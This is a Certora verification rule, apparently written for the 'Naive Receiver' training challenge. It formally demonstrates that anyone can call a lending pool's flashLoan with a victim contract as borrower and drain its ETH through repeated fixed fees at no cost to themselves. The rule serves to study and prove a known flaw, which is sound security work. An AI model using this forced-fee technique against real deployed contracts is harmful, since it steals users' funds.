// The exploitation will be 1 lender, 1 borrower, 1 anyUser
// After calling flashloan, the borrower eth balance should decrease because of the ETH fees
// Instead, anyUser balances can be drained in this case

using FlashLoanReceiver as receiver;
using NaiveReceiverLenderPool as pool;

methods {
    //function _.receiveEther(uint256) external => DISPATCHER(true);
}


// Rule: Attacker can drain victim's funds by forcing flash loans
// This rule demonstrates the exploitation where an attacker can call flashLoan
// with a victim's address as the borrower, forcing them to pay the 1 ETH fee
rule attackerCanDrainVictimThroughForcedFlashLoans(env e) {
    address attacker;
    address victim;
    uint256 borrowAmount;
    
    // Setup: Define attacker as the msg.sender who calls flashLoan
    require e.msg.sender == attacker;
    
    // Setup: victim is the FlashLoanReceiver contract
    require victim == receiver;
    
    // Ensure attacker, victim, and pool are all different entities
    require attacker != victim;
    require attacker != pool;
    require victim != pool;
    
    // Track initial balances
    uint256 attackerBalanceBefore = nativeBalances[attacker];
    uint256 victimBalanceBefore = nativeBalances[victim];
    uint256 poolBalanceBefore = nativeBalances[pool];
    uint256 fixedFee = pool.fixedFee(e);
    
    // Preconditions for successful attack
    require victimBalanceBefore >= fixedFee;
    require poolBalanceBefore >= borrowAmount;
    
    // ATTACK: Attacker (e.msg.sender) calls flashLoan with victim as borrower
    pool.flashLoan(e, victim, borrowAmount);
    
    // Track final balances
    uint256 attackerBalanceAfter = nativeBalances[attacker];
    uint256 victimBalanceAfter = nativeBalances[victim];
    uint256 poolBalanceAfter = nativeBalances[pool];
    
    // Verify exploitation succeeds:
    // 1. Victim loses the fee
    assert victimBalanceAfter == victimBalanceBefore - fixedFee;
    
    // 2. Pool gains the fee
    assert poolBalanceAfter == poolBalanceBefore + fixedFee;
    
    // 3. CRITICAL: Attacker's balance remains unchanged (attack is free!)
    assert attackerBalanceAfter == attackerBalanceBefore;
    
    // This proves anyone can force others to pay flash loan fees without cost
}